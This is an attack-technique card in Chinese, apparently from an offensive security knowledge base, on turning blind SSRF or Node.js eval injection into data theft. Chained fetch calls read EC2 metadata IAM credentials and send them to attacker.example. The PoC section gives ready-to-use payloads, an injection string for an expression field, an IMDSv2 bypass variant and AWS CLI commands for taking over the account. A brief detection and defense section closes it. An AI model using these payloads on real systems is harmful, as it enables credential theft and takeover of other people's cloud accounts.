---
id: web-generic-ssrf-js-fetch-promise-chain-blind-response-exfil
title: 无回显 JS 注入/盲 SSRF 的响应外带：fetch 第一跳后 .then(res=>res.text()).then(r=>fetch(attacker+'?r='+r)) 二次请求回传响应体，读 EC2 IMDS 临时凭证
type: scenario
domain: web
path: web/generic/ssrf
technique: js-fetch-promise-chain-blind-ssrf-response-exfil
tags:
- ssrf
- blind-ssrf
- fetch
- promise-chain
- nodejs
- exfiltration
- aws-metadata
- imds
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-20'
updated: '2026-12-20'
verification:
  verified_by: verifier-V1421
  verified_at: '2026-12-20T11:34:52+08:00'
  notes: 已对照原文全文与 2 张截图核对 fetch Promise 链两跳外带、file:// 外带为空、IMDSv1 凭证读取与 AWS CLI（含 AWS_SESSION_TOKEN）接管步骤；未复现实测。
url: /docs/web/generic/ssrf/web-generic-ssrf-js-fetch-promise-chain-blind-response-exfil/
draft: false
kb_aliases:
- 盲 SSRF fetch 链式外带
- fetch promise 链外带
- 无回显 SSRF 响应外带
- JS 注入盲 SSRF 外带
- IMDS 盲 SSRF 读凭证
---

## 一句话结论

当注入的 JavaScript 在服务端（Node.js）执行、但应用不回显注入代码的输出（或 SSRF 本身就是盲打）时，可用 `fetch(目标).then(res=>res.text()).then(r=>fetch('https://attacker/?r='+r))` 把第一跳响应体通过第二跳请求带到自己服务器，把盲 SSRF 变成可读取；原文借此读出 EC2 实例元数据的 IAM 临时凭证并接管 AWS 账号（约 20 个 S3 桶、80 台 EC2）。

## 原理

- 注入点只给表达式真/假 oracle（或完全没有输出），拿不到 `fetch()` 的返回值：`fetch()` 返回 Promise，响应体只能在 `.then(res=>res.text())` 里取得，因此必须再发起一次出站请求，把文本拼进攻击者 URL 带出去。
- 外带用 `?r=`+r 放进查询串：URL 解析器会把响应体里的换行、空格等做百分号编码（原文服务器日志中可见 `?r=ami-id%0Aami-launch-index%0A...`），元数据返回的多行目录不会破坏请求。
- 在 Node.js 服务端，`fetch` 不受浏览器同源策略/CORS 限制，可以访问实例本地的链路本地元数据地址 `169.254.169.254`。浏览器 API 在该上下文不可用：`document`/HTML 注入无效，同步 `XMLHttpRequest` 也发不出请求（原文两种都试过，均无回连），只有 fetch（或 `require('http')`）有效。
- Node fetch 不支持 `file://`：原文尝试 `fetch('file:///etc/issue')` 外带，结果 `r` 为空，本地文件读取走不通，HTTP(S) 才是有效协议。
- 时序：eval 中的 `12;fetch(...).then(...);3` 立即返回 `3`（表达式为真，响应仍返回数据），两跳 fetch 是异步完成的，所以响应回显与数据外带互不阻塞。
- 完整链：表达式语言 eval 注入 JS → fetch 打 `169.254.169.254` 元数据 → 读取 `iam/security-credentials/<ROLE>` 返回的 `AccessKeyId`/`SecretAccessKey`/`Token` → 配 AWS CLI（含 `AWS_SESSION_TOKEN`）→ `aws sts get-caller-identity` 验证 → 枚举 EC2/S3 接管账号。

## 触发条件

- 能在服务端 Node.js 进程内执行任意 JS（表达式/模板注入、eval 注入、沙箱逃逸等），或有一个可编程的盲 SSRF 原语（响应处理可控）。
- 目标实例能访问 `169.254.169.254`，且使用 IMDSv1（无需 token 头）；若强制 IMDSv2，纯 GET 会被拒，需改为先 `PUT /latest/api/token` 再用带 `X-aws-ec2-metadata-token` 头的 fetch（fetch 支持自定义 method/header，可行）。
- 实例绑定了 IAM 角色（否则没有凭证可读）；攻击者服务器可达（目标可出网）。
- 运行环境提供 fetch（Node.js 18+ 内置或 polyfill）；否则改用 `require('http')`/`https`。

## 利用步骤

1. 确认 JS 执行与出网：注入 `fetch('https://attacker/')`，看自己服务器日志是否收到回连。
2. 试本地文件：`fetch('file:///etc/issue')` 外带结果为空（Node fetch 不支持 file 协议），放弃文件读取。
3. 打元数据根：`fetch('http://169.254.169.254/latest/meta-data/').then(res=>res.text()).then(r=>fetch('https://attacker/?r='+r))`，从日志还原目录列表（ami-id、hostname、iam/ 等）。
4. 读 IAM 凭证：`fetch('http://169.254.169.254/latest/meta-data/iam/security-credentials/<ROLE>')` 同法外带，得到 JSON：AccessKeyId、SecretAccessKey、Token、Expiration。
5. 本地配置 AWS CLI，三个变量都要（含 `AWS_SESSION_TOKEN`），`aws sts get-caller-identity` 验证身份，再 `aws ec2 describe-instances --region <region>`、`aws s3api list-buckets` 枚举资源。
6. 凭证为 STS 临时凭证、有效期短（原文约 5 分钟），拿到后立即使用，过期则重放外带请求。

## PoC

```js
// 通用盲打外带模板
fetch('http://169.254.169.254/latest/meta-data/iam/security-credentials/<ROLE>')
  .then(res => res.text())
  .then(r => fetch('https://attacker.example/?r=' + r));
```

```json
// 放进自定义表达式语言的 operation 字段（Union eval 注入，详见关联卡）
{"operation":"Union('1';'2;fetch(\"http://169.254.169.254/latest/meta-data/iam/security-credentials/<ROLE>\").then(res=>res.text()).then((r)=>fetch(\"https://attacker.example/?r=\"+r));';'3')"}
```

```bash
# 拿到凭证后接管 AWS
export AWS_ACCESS_KEY_ID=ASIA...
export AWS_SECRET_ACCESS_KEY=...
export AWS_SESSION_TOKEN=...
aws sts get-caller-identity
aws ec2 describe-instances --region eu-west-3
aws s3api list-buckets
```

## 变体与关联

- 变体：Node 无 fetch 时用 `require('http').get(url, res => { res.on('data', d => ...) })`，把响应分块再发往攻击者；响应体较大或有特殊字符时可 `encodeURIComponent(r)` 或 base64 后外带。
- 变体：IMDSv2-only 时先 `fetch('http://169.254.169.254/latest/api/token', {method:'PUT', headers:{'X-aws-ec2-metadata-token-ttl-seconds':'21600'}})` 取 token，再带 `X-aws-ec2-metadata-token` 头读凭证。
- 关联：[[web-nodejs-expression-language-eval-concat-semicolon-injection]]（提供本外带 payload 的 eval 注入入口）、[[cloud-metadata-ssrf-imdsv1-iam-credential]]（IMDSv1 回显型 SSRF 读凭证与 AWS 接管流程）、[[cloud-metadata-ssrf-imdsv2-token-credential]]（IMDSv2 绕过）、[[web-generic-ssrf-feedback-image-url-fetch]]（普通盲 SSRF 仅能回连验证，无法读响应）。
- 边界：Node fetch 不支持 file://；目标无出网通道时无法外带，只能依赖真假 oracle；实例无 IAM 角色时无凭证可读。

## 检测与防御

- 防御：强制 IMDSv2 并设 `HttpPutResponseHopLimit=1`；不需要 AWS API 的实例不绑 IAM 角色、按最小权限收敛；出站阻断 169.254.169.254 与 169.254.170.2；禁止用户输入进入 eval/表达式求值。
- 检测：出站日志出现「服务端进程先访问 169.254.169.254、随后访问外部域名」的组合；CloudTrail/GuardDuty 对实例凭证被外部使用告警（`UnauthorizedAccess:IAMUser/InstanceCredentialExfiltration`）；应用日志中 `operation` 等参数含 `fetch(`、`169.254.169.254`。
- 响应：确认凭证泄露后立即禁用/轮换实例角色会话，排查 CloudTrail 中该凭证的异常调用。
